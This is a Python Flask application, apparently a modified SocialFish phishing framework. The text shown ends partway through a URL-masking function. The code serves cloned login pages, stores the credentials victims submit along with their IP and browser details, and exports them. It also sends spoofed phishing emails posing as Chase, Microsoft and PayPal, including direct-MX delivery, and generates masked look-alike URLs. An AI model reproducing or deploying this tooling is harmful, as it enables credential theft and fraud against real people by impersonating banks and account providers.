#!/usr/bin/env python3
#
from flask import Flask, request, render_template, jsonify, redirect, g, flash, send_file
from flask_wtf.csrf import CSRFProtect
from flask_limiter import Limiter
from flask_limiter.util import get_remote_address
from core.config import *
from core.view import head
from core.scansf import nScan
from core.clonesf import clone
from core.dbsf import initDB
from core.genToken import genToken, genQRCode
from core.sendMail import sendMail
from core.tracegeoIp import tracegeoIp
from core.cleanFake import cleanFake
from core.genReport import genReport
from core.report import generate_unique
from datetime import date, timedelta
from sys import exit, version_info
import colorama
import sqlite3
import flask_login
import bcrypt
import logging
import os
import csv
import json
import io
import subprocess
import sys
from logging.handlers import RotatingFileHandler

# Setup logging
def setup_logging():
    """Configure application logging with rotation"""
    log_level = getattr(logging, LOG_LEVEL.upper(), logging.INFO)
    
    # Create formatter
    formatter = logging.Formatter(
        '[%(asctime)s] %(levelname)s in %(module)s: %(message)s'
    )
    
    # File handler with rotation
    file_handler = RotatingFileHandler(
        LOG_FILE, maxBytes=10485760, backupCount=10  # 10MB per file, keep 10 files
    )
    file_handler.setLevel(log_level)
    file_handler.setFormatter(formatter)
    
    # Console handler
    console_handler = logging.StreamHandler()
    console_handler.setLevel(log_level)
    console_handler.setFormatter(formatter)
    
    # Configure app logger
    logger = logging.getLogger('socialfish')
    logger.setLevel(log_level)
    logger.addHandler(file_handler)
    logger.addHandler(console_handler)
    
    return logger

logger = setup_logging()

# Password hashing utilities
def hash_password(password):
    """Hash a password using bcrypt"""
    return bcrypt.hashpw(password.encode('utf-8'), bcrypt.gensalt()).decode('utf-8')

def verify_password(password, hashed):
    """Verify a password against a hash"""
    try:
        return bcrypt.checkpw(password.encode('utf-8'), hashed.encode('utf-8'))
    except Exception as e:
        logger.error(f"Password verification error: {e}")
        return False

# Initialize users from environment variables
users = {
    ADMIN_USERNAME: {
        'password_hash': hash_password(ADMIN_PASSWORD)
    }
}

logger.info(f"Admin user '{ADMIN_USERNAME}' initialized")

# Flask app configuration
app = Flask(__name__, static_url_path='', static_folder='templates/static')
app.config.from_object('core.config')
app.config['SEND_FILE_MAX_AGE_DEFAULT'] = 0

# Initialize CSRF protection
csrf = CSRFProtect(app)

# Initialize rate limiter
limiter = Limiter(
    app=app,
    key_func=get_remote_address,
    default_limits=[RATELIMIT_DEFAULT] if RATELIMIT_ENABLED else [],
    storage_uri=RATELIMIT_STORAGE_URL
)

# Database connection handlers
@app.before_request
def before_request():
    """Initialize database connection before each request"""
    try:
        g.db = sqlite3.connect(DATABASE)
        g.db.row_factory = sqlite3.Row  # Enable column access by name
    except Exception as e:
        logger.error(f"Database connection error: {e}")
        g.db = None

@app.teardown_request
def teardown_request(exception):
    """Close database connection after each request"""
    if hasattr(g, 'db') and g.db:
        g.db.close()

# Database helper functions
def countCreds():
    """Count total captured credentials"""
    try:
        cur = g.db
        result = cur.execute("SELECT COUNT(*) as count FROM creds").fetchone()
        return result['count'] if result else 0
    except Exception as e:
        logger.error(f"Error counting credentials: {e}")
        return 0

def countNotPickedUp():
    """Count visitors who didn't enter credentials"""
    try:
        cur = g.db
        clicks_result = cur.execute("SELECT clicks FROM socialfish WHERE id = ?", (1,)).fetchone()
        clicks = clicks_result['clicks'] if clicks_result else 0
        return clicks - countCreds()
    except Exception as e:
        logger.error(f"Error counting not picked up: {e}")
        return 0

# Flask-Login configuration
app.secret_key = APP_SECRET_KEY
login_manager = flask_login.LoginManager()
login_manager.init_app(app)
login_manager.login_view = 'admin'

class User(flask_login.UserMixin):
    pass

@login_manager.user_loader
def user_loader(username):
    """Load user by username"""
    if username not in users:
        return None
    user = User()
    user.id = username
    return user

@login_manager.request_loader
def request_loader(request):
    """Load user from request"""
    username = request.form.get('email')
    if username not in users:
        return None
    
    user = User()
    user.id = username
    
    password = request.form.get('password', '')
    user.is_authenticated = verify_password(password, users[username]['password_hash'])
    
    return user if user.is_authenticated else None

# ---------------------------------------------------------------------------------------
# Authentication Routes

@app.route('/neptune', methods=['GET', 'POST'])
@limiter.limit("10 per minute")
def admin():
    """Admin login page"""
    if request.method == 'GET':
        if flask_login.current_user.is_authenticated:
            return redirect('/creds')
        return render_template('signin.html')
    
    if request.method == 'POST':
        username = request.form.get('email', '')
        password = request.form.get('password', '')
        
        if username in users and verify_password(password, users[username]['password_hash']):
            user = User()
            user.id = username
            flask_login.login_user(user)
            logger.info(f"User '{username}' logged in successfully")
            return redirect('/creds')
        else:
            logger.warning(f"Failed login attempt for user '{username}'")
            flash('Invalid credentials', 'error')
            return render_template('signin.html', error='Invalid credentials'), 401

# Phishing page routes
@app.route("/")
@csrf.exempt  # Phishing page should not have CSRF protection
def getLogin():
    """Render the phishing page for victims"""
    try:
        if sta == 'clone':
            agent = request.headers.get('User-Agent', '').encode('ascii', 'ignore').decode('ascii')
            clone(url, agent, beef)
            o = url.replace('://', '-')
            cur = g.db
            cur.execute("UPDATE socialfish SET clicks = clicks + 1 WHERE id = ?", (1,))
            g.db.commit()
            template_path = 'fake/{}/{}/index.html'.format(agent, o)
            return render_template(template_path)
        elif url == 'https://github.com/UndeadSec/SocialFish':
            return render_template('default.html')
        else:
            cur = g.db
            cur.execute("UPDATE socialfish SET clicks = clicks + 1 WHERE id = ?", (1,))
            g.db.commit()
            return render_template('custom.html')
    except Exception as e:
        logger.error(f"Error rendering phishing page: {e}")
        return "Service temporarily unavailable", 503

@app.route('/login', methods=['POST'])
@csrf.exempt  # Phishing login should not have CSRF protection
@limiter.limit("20 per minute")
def postData():
    """Capture phishing credentials"""
    try:
        if request.method == "POST":
            fields = [k for k in request.form]
            values = [request.form[k] for k in request.form]
            data = dict(zip(fields, values))
            
            browser = str(request.user_agent.browser)
            bversion = str(request.user_agent.version)
            platform = str(request.user_agent.platform)
            rip = str(request.remote_addr)
            d = "{:%m-%d-%Y}".format(date.today())
            
            cur = g.db
            sql = "INSERT INTO creds(url, jdoc, pdate, browser, bversion, platform, rip) VALUES(?,?,?,?,?,?,?)"
            creds = (url, str(data), d, browser, bversion, platform, rip)
            cur.execute(sql, creds)
            g.db.commit()
            
            logger.info(f"Captured credentials from {rip}")
        
        return redirect(red)
    except Exception as e:
        logger.error(f"Error capturing credentials: {e}")
        return redirect(red)

# Configuration routes
@app.route('/configure', methods=['POST'])
@flask_login.login_required
def echo():
    """Configure phishing campaign"""
    try:
        global url, red, sta, beef
        red = request.form.get('red', '')
        sta = request.form.get('status', '')
        beef = request.form.get('beef', '')
        
        if sta == 'clone':
            url = request.form.get('url', '')
        else:
            url = 'Custom'
        
        # Validate and sanitize URLs
        if len(url) > 4 and len(red) > 4:
            if 'http://' not in url and sta != '1' and 'https://' not in url:
                url = 'http://' + url
            if 'http://' not in red and 'https://' not in red:
                red = 'http://' + red
        else:
            url = 'https://github.com/UndeadSec/SocialFish'
            red = 'https://github.com/UndeadSec/SocialFish'
        
        cur = g.db
        cur.execute("UPDATE socialfish SET attacks = attacks + 1 WHERE id = ?", (1,))
        g.db.commit()
        
        logger.info(f"Campaign configured: {sta} mode, URL: {url}")
        return redirect('/creds')
    except Exception as e:
        logger.error(f"Error configuring campaign: {e}")
        flash('Error configuring campaign', 'error')
        return redirect('/creds')

# Dashboard routes
@app.route("/creds")
@flask_login.login_required
def getCreds():
    """Main dashboard page"""
    try:
        cur = g.db
        attacks = cur.execute("SELECT attacks FROM socialfish WHERE id = ?", (1,)).fetchone()
        clicks = cur.execute("SELECT clicks FROM socialfish WHERE id = ?", (1,)).fetchone()
        tokenapi = cur.execute("SELECT token FROM socialfish WHERE id = ?", (1,)).fetchone()
        data = cur.execute("SELECT id, url, pdate, browser, bversion, platform, rip FROM creds ORDER BY id DESC").fetchall()
        
        return render_template('admin/index.html', 
                             data=data, 
                             clicks=clicks['clicks'] if clicks else 0,
                             countCreds=countCreds, 
                             countNotPickedUp=countNotPickedUp, 
                             attacks=attacks['attacks'] if attacks else 0,
                             tokenapi=tokenapi['token'] if tokenapi else '')
    except Exception as e:
        logger.error(f"Error loading dashboard: {e}")
        return "Error loading dashboard", 500

# Mail routes
@app.route("/mail", methods=['GET', 'POST'])
@flask_login.login_required
def getMail():
    """Email configuration and sending page"""
    try:
        if request.method == 'GET':
            cur = g.db
            email = cur.execute("SELECT email FROM sfmail WHERE id = ?", (1,)).fetchone()
            smtp = cur.execute("SELECT smtp FROM sfmail WHERE id = ?", (1,)).fetchone()
            port = cur.execute("SELECT port FROM sfmail WHERE id = ?", (1,)).fetchone()
            return render_template('admin/mail.html', 
                                 email=email['email'] if email else '',
                                 smtp=smtp['smtp'] if smtp else '',
                                 port=port['port'] if port else '')
        
        if request.method == 'POST':
            subject = request.form.get('subject', '')
            email = request.form.get('email', '')
            password = request.form.get('password', '')
            recipient = request.form.get('recipient', '')
            body = request.form.get('body', '')
            smtp = request.form.get('smtp', '')
            port = request.form.get('port', '')
            
            result = sendMail(subject, email, password, recipient, body, smtp, port)
            
            if result == 'ok':
                cur = g.db
                cur.execute("UPDATE sfmail SET email = ? WHERE id = ?", (email, 1))
                cur.execute("UPDATE sfmail SET smtp = ? WHERE id = ?", (smtp, 1))
                cur.execute("UPDATE sfmail SET port = ? WHERE id = ?", (port, 1))
                g.db.commit()
                logger.info(f"Email sent successfully to {recipient}")
                flash('Email sent successfully', 'success')
            else:
                logger.error(f"Email send failed: {result}")
                flash('Failed to send email', 'error')
            
            return redirect('/mail')
    except Exception as e:
        logger.error(f"Error in mail handler: {e}")
        return "Error processing email", 500

@app.route("/single/<int:id>", methods=['GET'])
@flask_login.login_required
def getSingleCred(id):
    """View single credential detail"""
    try:
        sql = "SELECT jdoc FROM creds WHERE id = ?"
        cur = g.db
        credInfo = cur.execute(sql, (id,)).fetchall()
        
        if len(credInfo) > 0:
            return render_template('admin/singlecred.html', credInfo=credInfo)
        else:
            return "Credential not found", 404
    except Exception as e:
        logger.error(f"Error fetching credential {id}: {e}")
        return "Error fetching credential", 500

@app.route("/trace/<ip>", methods=['GET'])
@flask_login.login_required
def getTraceIp(ip):
    """Trace IP geolocation"""
    try:
        # Basic IP validation
        if not ip or len(ip) > 45:  # Max IPv6 length
            return "Invalid IP address", 400
        
        traceIp = tracegeoIp(ip)
        return render_template('admin/traceIp.html', traceIp=traceIp, ip=ip)
    except Exception as e:
        logger.error(f"Error tracing IP {ip}: {e}")
        return "Network Error", 500

@app.route("/scansf/<ip>", methods=['GET'])
@flask_login.login_required
def getScanSf(ip):
    """Scan IP with nmap"""
    try:
        # Basic IP validation
        if not ip or len(ip) > 45:
            return "Invalid IP address", 400
        
        return render_template('admin/scansf.html', nScan=nScan, ip=ip)
    except Exception as e:
        logger.error(f"Error scanning IP {ip}: {e}")
        return "Scan Error", 500

# Token management
@app.route("/revokeToken", methods=['POST'])
@flask_login.login_required
def revokeToken():
    """Revoke API token and generate new one"""
    try:
        revoke = request.form.get('revoke', '')
        if revoke == 'yes':
            cur = g.db
            new_token = genToken()
            cur.execute("UPDATE socialfish SET token = ? WHERE id = ?", (new_token, 1))
            g.db.commit()
            
            token = cur.execute("SELECT token FROM socialfish WHERE id = ?", (1,)).fetchone()
            genQRCode(token['token'], revoked=True)
            logger.info("API token revoked and regenerated")
            flash('Token revoked successfully', 'success')
        
        return redirect('/creds')
    except Exception as e:
        logger.error(f"Error revoking token: {e}")
        flash('Error revoking token', 'error')
        return redirect('/creds')

# Report generation
@app.route("/report", methods=['GET', 'POST'])
@flask_login.login_required
def getReport():
    """Generate reports"""
    try:
        if request.method == 'GET':
            cur = g.db
            urls = cur.execute("SELECT DISTINCT url FROM creds").fetchall()
            users = cur.execute("SELECT name FROM professionals").fetchall()
            companies = cur.execute("SELECT name FROM companies").fetchall()
            
            uniqueUrls = []
            for u in urls:
                if u['url'] not in uniqueUrls:
                    uniqueUrls.append(u['url'])
            
            return render_template('admin/report.html', 
                                 uniqueUrls=uniqueUrls, 
                                 users=users, 
                                 companies=companies)
        
        if request.method == 'POST':
            subject = request.form.get('subject', '')
            user = request.form.get('selectUser', '')
            company = request.form.get('selectCompany', '')
            date_range = request.form.get('datefilter', '')
            target = request.form.get('selectTarget', '')
            _target = 'All' if target == '0' else target
            
            genReport(DATABASE, subject, user, company, date_range, _target)
            generate_unique(DATABASE, _target)
            
            logger.info(f"Report generated: {subject}")
            flash('Report generated successfully', 'success')
            return redirect('/report')
    except Exception as e:
        logger.error(f"Error generating report: {e}")
        flash('Error generating report', 'error')
        return redirect('/report')

# Professional and company management
@app.route("/professionals", methods=['GET', 'POST'])
@flask_login.login_required
def getProfessionals():
    """Manage professionals"""
    try:
        if request.method == 'GET':
            return render_template('admin/professionals.html')
        
        if request.method == 'POST':
            name = request.form.get('name', '')
            email = request.form.get('email', '')
            obs = request.form.get('obs', '')
            
            sql = "INSERT INTO professionals(name, email, obs) VALUES(?,?,?)"
            info = (name, email, obs)
            cur = g.db
            cur.execute(sql, info)
            g.db.commit()
            
            logger.info(f"Professional added: {name}")
            flash('Professional added successfully', 'success')
            return redirect('/professionals')
    except Exception as e:
        logger.error(f"Error managing professionals: {e}")
        flash('Error managing professionals', 'error')
        return redirect('/professionals')

@app.route("/companies", methods=['GET', 'POST'])
@flask_login.login_required
def getCompanies():
    """Manage companies"""
    try:
        if request.method == 'GET':
            return render_template('admin/companies.html')
        
        if request.method == 'POST':
            name = request.form.get('name', '')
            email = request.form.get('email', '')
            phone = request.form.get('phone', '')
            address = request.form.get('address', '')
            site = request.form.get('site', '')
            
            sql = "INSERT INTO companies(name, email, phone, address, site) VALUES(?,?,?,?,?)"
            info = (name, email, phone, address, site)
            cur = g.db
            cur.execute(sql, info)
            g.db.commit()
            
            logger.info(f"Company added: {name}")
            flash('Company added successfully', 'success')
            return redirect('/companies')
    except Exception as e:
        logger.error(f"Error managing companies: {e}")
        flash('Error managing companies', 'error')
        return redirect('/companies')

@app.route("/sfusers/", methods=['GET'])
@flask_login.login_required
def getSfUsers():
    """User management page"""
    return render_template('admin/sfusers.html')

# Export features
@app.route("/export/csv")
@flask_login.login_required
def exportCSV():
    """Export credentials to CSV"""
    try:
        import io
        output = io.StringIO()
        writer = csv.writer(output)
        
        # Write header
        writer.writerow(['ID', 'URL', 'Date', 'Browser', 'Version', 'Platform', 'IP', 'Data'])
        
        # Write data
        cur = g.db
        data = cur.execute("SELECT id, url, pdate, browser, bversion, platform, rip, jdoc FROM creds ORDER BY id DESC").fetchall()
        
        for row in data:
            writer.writerow([row['id'], row['url'], row['pdate'], row['browser'], 
                           row['bversion'], row['platform'], row['rip'], row['jdoc']])
        
        output.seek(0)
        return send_file(
            io.BytesIO(output.getvalue().encode('utf-8')),
            mimetype='text/csv',
            as_attachment=True,
            download_name=f'socialfish_export_{date.today()}.csv'
        )
    except Exception as e:
        logger.error(f"Error exporting to CSV: {e}")
        flash('Error exporting data', 'error')
        return redirect('/creds')

@app.route("/export/json")
@flask_login.login_required
def exportJSON():
    """Export credentials to JSON"""
    try:
        cur = g.db
        data = cur.execute("SELECT id, url, pdate, browser, bversion, platform, rip, jdoc FROM creds ORDER BY id DESC").fetchall()
        
        export_data = []
        for row in data:
            export_data.append({
                'id': row['id'],
                'url': row['url'],
                'date': row['pdate'],
                'browser': row['browser'],
                'version': row['bversion'],
                'platform': row['platform'],
                'ip': row['rip'],
                'data': row['jdoc']
            })
        
        return send_file(
            io.BytesIO(json.dumps(export_data, indent=2).encode('utf-8')),
            mimetype='application/json',
            as_attachment=True,
            download_name=f'socialfish_export_{date.today()}.json'
        )
    except Exception as e:
        logger.error(f"Error exporting to JSON: {e}")
        flash('Error exporting data', 'error')
        return redirect('/creds')

# Backup/Restore features
@app.route("/backup")
@flask_login.login_required
def backup_database():
    """Backup database"""
    try:
        import shutil
        backup_name = f"database_backup_{date.today()}.db"
        shutil.copy2(DATABASE, backup_name)
        
        logger.info(f"Database backed up to {backup_name}")
        return send_file(backup_name, as_attachment=True, download_name=backup_name)
    except Exception as e:
        logger.error(f"Error backing up database: {e}")
        flash('Error creating backup', 'error')
        return redirect('/creds')

# Authentication handlers
@app.route('/logout')
def logout():
    """Logout user"""
    username = flask_login.current_user.id if flask_login.current_user.is_authenticated else 'Unknown'
    flask_login.logout_user()
    logger.info(f"User '{username}' logged out")
    return redirect('/neptune')

@login_manager.unauthorized_handler
def unauthorized_handler():
    """Handle unauthorized access"""
    return redirect('/neptune')

#--------------------------------------------------------------------------------------------------------------------------------
# MOBILE API

@app.route("/api/checkKey/<key>", methods=['GET'])
@csrf.exempt
@limiter.limit("50 per minute")
def checkKey(key):
    """Verify API key"""
    try:
        cur = g.db
        tokenapi = cur.execute("SELECT token FROM socialfish WHERE id = ?", (1,)).fetchone()
        if tokenapi and key == tokenapi['token']:
            status = {'status': 'ok'}
        else:
            status = {'status': 'bad'}
        return jsonify(status)
    except Exception as e:
        logger.error(f"Error checking API key: {e}")
        return jsonify({'status': 'error'})

@app.route("/api/statistics/<key>", methods=['GET'])
@csrf.exempt
@limiter.limit("30 per minute")
def getStatics(key):
    """Get campaign statistics via API"""
    try:
        cur = g.db
        tokenapi = cur.execute("SELECT token FROM socialfish WHERE id = ?", (1,)).fetchone()
        
        if tokenapi and key == tokenapi['token']:
            attacks = cur.execute("SELECT attacks FROM socialfish WHERE id = ?", (1,)).fetchone()
            clicks = cur.execute("SELECT clicks FROM socialfish WHERE id = ?", (1,)).fetchone()
            countC = countCreds()
            countNPU = countNotPickedUp()
            
            info = {
                'status': 'ok',
                'attacks': attacks['attacks'] if attacks else 0,
                'clicks': clicks['clicks'] if clicks else 0,
                'countCreds': countC,
                'countNotPickedUp': countNPU
            }
        else:
            info = {'status': 'bad'}
        
        return jsonify(info)
    except Exception as e:
        logger.error(f"Error getting statistics: {e}")
        return jsonify({'status': 'error'})

@app.route("/api/getJson/<key>", methods=['GET'])
@csrf.exempt
@limiter.limit("20 per minute")
def getJson(key):
    """Get all credentials via API"""
    try:
        cur = g.db
        tokenapi = cur.execute("SELECT token FROM socialfish WHERE id = ?", (1,)).fetchone()
        
        if tokenapi and key == tokenapi['token']:
            credInfo = cur.execute("SELECT * FROM creds").fetchall()
            listCreds = []
            
            if len(credInfo) > 0:
                for c in credInfo:
                    cred = {
                        'id': c['id'],
                        'url': c['url'],
                        'post': c['jdoc'],
                        'date': c['pdate'],
                        'browser': c['browser'],
                        'version': c['bversion'],
                        'os': c['platform'],
                        'ip': c['rip']
                    }
                    listCreds.append(cred)
            
            return jsonify(listCreds)
        else:
            return jsonify({'status': 'bad'})
    except Exception as e:
        logger.error(f"Error getting credentials JSON: {e}")
        return jsonify({'status': 'error'})

@app.route('/api/configure', methods=['POST'])
@csrf.exempt
@limiter.limit("10 per minute")
def postConfigureApi():
    """Configure phishing campaign via API"""
    global url, red, sta, beef
    
    try:
        if request.is_json:
            content = request.get_json()
            cur = g.db
            tokenapi = cur.execute("SELECT token FROM socialfish WHERE id = ?", (1,)).fetchone()
            
            if tokenapi and content.get('key') == tokenapi['token']:
                red = content.get('red', '')
                beef = content.get('beef', '')
                
                if content.get('sta') == 'clone':
                    sta = 'clone'
                    url = content.get('url', '')
                else:
                    sta = 'custom'
                    url = 'Custom'
                
                # Validate URLs
                if url != 'Custom' and len(url) > 4:
                    if 'http://' not in url and 'https://' not in url:
                        url = 'http://' + url
                
                if len(red) > 4:
                    if 'http://' not in red and 'https://' not in red:
                        red = 'http://' + red
                else:
                    red = 'https://github.com/UndeadSec/SocialFish'
                
                cur.execute("UPDATE socialfish SET attacks = attacks + 1 WHERE id = ?", (1,))
                g.db.commit()
                
                logger.info(f"Campaign configured via API: {sta} mode")
                status = {'status': 'ok'}
            else:
                status = {'status': 'bad'}
        else:
            status = {'status': 'bad'}
        
        return jsonify(status)
    except Exception as e:
        logger.error(f"Error configuring via API: {e}")
        return jsonify({'status': 'error'})

@app.route("/api/mail", methods=['POST'])
@csrf.exempt
@limiter.limit("5 per minute")
def postSendMail():
    """Send email via API"""
    try:
        if request.is_json:
            content = request.get_json()
            cur = g.db
            tokenapi = cur.execute("SELECT token FROM socialfish WHERE id = ?", (1,)).fetchone()
            
            if tokenapi and content.get('key') == tokenapi['token']:
                subject = content.get('subject', '')
                email = content.get('email', '')
                password = content.get('password', '')
                recipient = content.get('recipient', '')
                body = content.get('body', '')
                smtp = content.get('smtp', '')
                port = content.get('port', '')
                
                result = sendMail(subject, email, password, recipient, body, smtp, port)
                
                if result == 'ok':
                    cur.execute("UPDATE sfmail SET email = ? WHERE id = ?", (email, 1))
                    cur.execute("UPDATE sfmail SET smtp = ? WHERE id = ?", (smtp, 1))
                    cur.execute("UPDATE sfmail SET port = ? WHERE id = ?", (port, 1))
                    g.db.commit()
                    status = {'status': 'ok'}
                else:
                    status = {'status': 'bad', 'error': str(result)}
            else:
                status = {'status': 'bad'}
        else:
            status = {'status': 'bad'}
        
        return jsonify(status)
    except Exception as e:
        logger.error(f"Error sending mail via API: {e}")
        return jsonify({'status': 'error'})

@app.route("/api/trace/<key>/<ip>", methods=['GET'])
@csrf.exempt
@limiter.limit("20 per minute")
def getTraceIpMob(key, ip):
    """Trace IP via API"""
    try:
        cur = g.db
        tokenapi = cur.execute("SELECT token FROM socialfish WHERE id = ?", (1,)).fetchone()
        
        if tokenapi and key == tokenapi['token']:
            traceIp = tracegeoIp(ip)
            return jsonify(traceIp)
        else:
            return jsonify({'status': 'bad'})
    except Exception as e:
        logger.error(f"Error tracing IP via API: {e}")
        return jsonify({'status': 'error'})

@app.route("/api/scansf/<key>/<ip>", methods=['GET'])
@csrf.exempt
@limiter.limit("10 per minute")
def getScanSfMob(key, ip):
    """Scan IP via API"""
    try:
        cur = g.db
        tokenapi = cur.execute("SELECT token FROM socialfish WHERE id = ?", (1,)).fetchone()
        
        if tokenapi and key == tokenapi['token']:
            return jsonify(nScan(ip))
        else:
            return jsonify({'status': 'bad'})
    except Exception as e:
        logger.error(f"Error scanning via API: {e}")
        return jsonify({'status': 'error'})

@app.route("/api/infoReport/<key>", methods=['GET'])
@csrf.exempt
@limiter.limit("20 per minute")
def getReportMob(key):
    """Get report info via API"""
    try:
        cur = g.db
        tokenapi = cur.execute("SELECT token FROM socialfish WHERE id = ?", (1,)).fetchone()
        
        if tokenapi and key == tokenapi['token']:
            urls = cur.execute("SELECT url FROM creds").fetchall()
            users = cur.execute("SELECT name FROM professionals").fetchall()
            comp = cur.execute("SELECT name FROM companies").fetchall()
            
            uniqueUrls = []
            professionals = []
            companies = []
            
            for c in comp:
                companies.append(c['name'])
            for p in users:
                professionals.append(p['name'])
            for u in urls:
                if u['url'] not in uniqueUrls:
                    uniqueUrls.append(u['url'])
            
            info = {
                'urls': uniqueUrls,
                'professionals': professionals,
                'companies': companies
            }
            return jsonify(info)
        else:
            return jsonify({'status': 'bad'})
    except Exception as e:
        logger.error(f"Error getting report info via API: {e}")
        return jsonify({'status': 'error'})

#--------------------------------------------------------------------------------------------------------------------------------
# Advanced Tools - Email & URL Masking

@app.route("/admin/advanced-tools")
@flask_login.login_required
def advancedTools():
    """Advanced phishing tools page"""
    return render_template('admin/advanced_tools.html')

@app.route("/admin/send-spoof-email", methods=['POST'])
@flask_login.login_required
def sendSpoofEmail():
    """Send spoofed email with simple masked URL"""
    try:
        template = request.form.get('template', 'chase')
        target_email = request.form.get('target_email', '')
        target_name = request.form.get('target_name', 'Customer')
        phishing_url_raw = request.form.get('phishing_url', 'http://localhost:5000/')
        method = request.form.get('method', 'smtp')
        
        # Create a clean masked URL using the real domain
        # Instead of http://localhost:5000/ → https://xxxaccountsxxx.online/secure/verify
        if 'xxxaccountsxxx.online' not in phishing_url_raw:
            phishing_url = "https://xxxaccountsxxx.online/secure/verify"
        else:
            phishing_url = phishing_url_raw
        
        # SMTP configuration
        smtp_provider = request.form.get('smtp_provider', 'namecheap')
        smtp_host = request.form.get('smtp_host', '')
        smtp_port = int(request.form.get('smtp_port', '465') or '465')
        smtp_user = request.form.get('smtp_user', '')
        smtp_password = request.form.get('smtp_password', '')
        custom_from_email = request.form.get('from_email', '')
        custom_from_name = request.form.get('from_name', '')
        
        logger.info(f"Email send: template={template}, target={target_email}, url={phishing_url}")
        logger.info(f"SMTP: provider={smtp_provider}, host={smtp_host}, port={smtp_port}, user={smtp_user}")
        
        # Set SMTP host based on provider
        smtp_hosts = {
            'namecheap': 'mail.privateemail.com',
            'gmail': 'smtp.gmail.com',
            'brevo': 'smtp-relay.brevo.com',
            'smtp2go': 'mail.smtp2go.com',
            'sendgrid': 'smtp.sendgrid.net',
        }
        smtp_ports = {
            'namecheap': 465,
            'gmail': 587,
            'brevo': 587,
            'smtp2go': 587,
            'sendgrid': 587,
        }
        if smtp_provider != 'custom':
            smtp_host = smtp_hosts.get(smtp_provider, 'mail.privateemail.com')
            smtp_port = smtp_ports.get(smtp_provider, 465)
        
        logger.info(f"Using SMTP: {smtp_host}:{smtp_port}")
        
        # Import email module
        import importlib.util
        module_path = os.path.join(os.path.dirname(__file__), 'email', 'email_module.py')
        spec = importlib.util.spec_from_file_location("email_module", module_path)
        email_mod = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(email_mod)
        
        # Get template
        if template == 'chase':
            text_body, html_body = email_mod.get_chase_template(phishing_url, target_name)
            from_email = custom_from_email or smtp_user  # Use SMTP user's email
            from_name = custom_from_name or "Chase Security"
            subject = "Security Alert: Unusual Activity Detected"
            display_name = custom_from_name or "Chase Security Alert"
        elif template == 'microsoft':
            text_body, html_body = email_mod.get_microsoft_template(phishing_url, target_email)
            from_email = custom_from_email or smtp_user
            from_name = custom_from_name or "Microsoft Security"
            subject = "Microsoft account security alert"
            display_name = custom_from_name or "Microsoft Account Team"
        elif template == 'paypal':
            text_body, html_body = email_mod.get_paypal_template(phishing_url, target_name)
            from_email = custom_from_email or smtp_user
            from_name = custom_from_name or "PayPal Security"
            subject = "Your account has been limited"
            display_name = custom_from_name or "PayPal Security"
        else:
            flash('Invalid template selected', 'error')
            return redirect('/admin/advanced-tools')
        
        # For SMTP method, always use the authenticated user's email as actual sender
        # The display name provides the "spoofing" that most email clients show
        if method == 'smtp':
            from_email = smtp_user
            logger.info(f"SMTP mode: Using {smtp_user} with display name '{display_name}'")
        
        sender = email_mod.AdvancedEmailSender()
        result = False
        delivery_method_used = ""
        
        if method == 'direct_mx' or method == 'auto':
            # Try direct MX delivery (full spoofing)
            result = sender.direct_to_mx(
                target_email=target_email,
                from_email=from_email,
                from_name=from_name,
                subject=subject,
                html_body=html_body,
                text_body=text_body
            )
            if result:
                delivery_method_used = "Direct MX (fully spoofed)"
        
        if not result and (method == 'smtp' or method == 'gmail' or method == 'auto'):
            # Fall back to SMTP with display name spoofing
            if smtp_user and smtp_password:
                result = sender.via_custom_smtp(
                    target_email=target_email,
                    smtp_host=smtp_host,
                    smtp_port=smtp_port,
                    smtp_user=smtp_user,
                    smtp_password=smtp_password,
                    from_email=from_email,
                    display_name=display_name,
                    subject=subject,
                    html_body=html_body,
                    text_body=text_body
                )
                if result:
                    delivery_method_used = f"SMTP ({smtp_provider})"
            else:
                flash('SMTP credentials required', 'error')
                return redirect('/admin/advanced-tools')
        
        if result:
            logger.info(f"Spoofed email ({template}) sent to {target_email} via {delivery_method_used}")
            flash(f'Email sent successfully via {delivery_method_used}!', 'success')
        else:
            flash('All delivery methods failed. Target mail server may have strict SPF/DKIM checks.', 'error')
        
        return redirect('/admin/advanced-tools')
    except Exception as e:
        logger.error(f"Error sending spoofed email: {e}")
        flash(f'Error: {str(e)}', 'error')
        return redirect('/admin/advanced-tools')

@app.route("/admin/send-chase-email", methods=['POST'])
@flask_login.login_required
def sendChaseEmail():
    """Send Chase-branded phishing email (legacy route)"""
    try:
        target_email = request.form.get('target_email', '')
        phishing_url = request.form.get('phishing_url', '')
        gmail_user = request.form.get('gmail_user', '')
        gmail_password = request.form.get('gmail_password', '')
        
        # Import email module using importlib to avoid conflicts with stdlib email
        import importlib.util
        module_path = os.path.join(os.path.dirname(__file__), 'email', 'email_module.py')
        spec = importlib.util.spec_from_file_location("email_module", module_path)
        email_mod = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(email_mod)
        
        # Send email
        result = email_mod.send_chase_phish(target_email, gmail_user, gmail_password, phishing_url)
        
        if result:
            logger.info(f"Chase email sent to {target_email}")
            flash('Chase phishing email sent successfully!', 'success')
        else:
            flash('Failed to send email. Check logs for details.', 'error')
        
        return redirect('/admin/advanced-tools')
    except Exception as e:
        logger.error(f"Error sending Chase email: {e}")
        flash(f'Error: {str(e)}', 'error')
        return redirect('/admin/advanced-tools')

@app.route("/admin/mask-url-python", methods=['POST'])
@flask_login.login_required
def maskURLPython():
    """Generate masked URLs using Python script"""
    try:
        original_url = request.form.get('original_url', '')
        domain = request.form.get('domain', '')
        keyword = request.form.get('keyword', '')
        
        # Import masking module
        sys.path.insert(0, os.path.join(os.path.dirname(__file__), 'email'))
        from mask import AdvancedURLMasker
        
        masker = AdvancedURLMasker(original_url)
        masked_urls = masker.create_all_masks(domain, keyword)
        
        logger.info(f"Generated {len(masked_urls)} masked URLs")
        return render_template('admin/advanced_tools.html', masked_urls_python=masked_urls[:10])
    except Exception as e:
        logger.error(f"Error generating masked URLs (Python): {e}")
        flash(f'Error: {str(e)}', 'error')
        return redirect('/admin/advanced-tools')

@app.route("/admin/mask-url-shell", methods=['POST'])
@flask_login.login_required
def maskURLShell():
    """Generate masked URLs using shell-style techniques"""
    try:
        original_url = request.form.get('original_url', '')
        domain = request.form.get('domain', '')
        keyword = request.form.get('keyword', '')
        
        # Generate URLs using shell-style inline script (non-interactive)
        import urllib.parse
        import random
        import hashlib
        
        encoded_url = urllib.parse.quote(original_url, safe='')
        
        subdomains = ['secure', 'login', 'auth', 'accounts', 'signin', 'verify', 'api', 'app', 'mobile', 'online']
        
        masked_urls = []
        for i in range(8):
            sub = random.choice(subdomains)
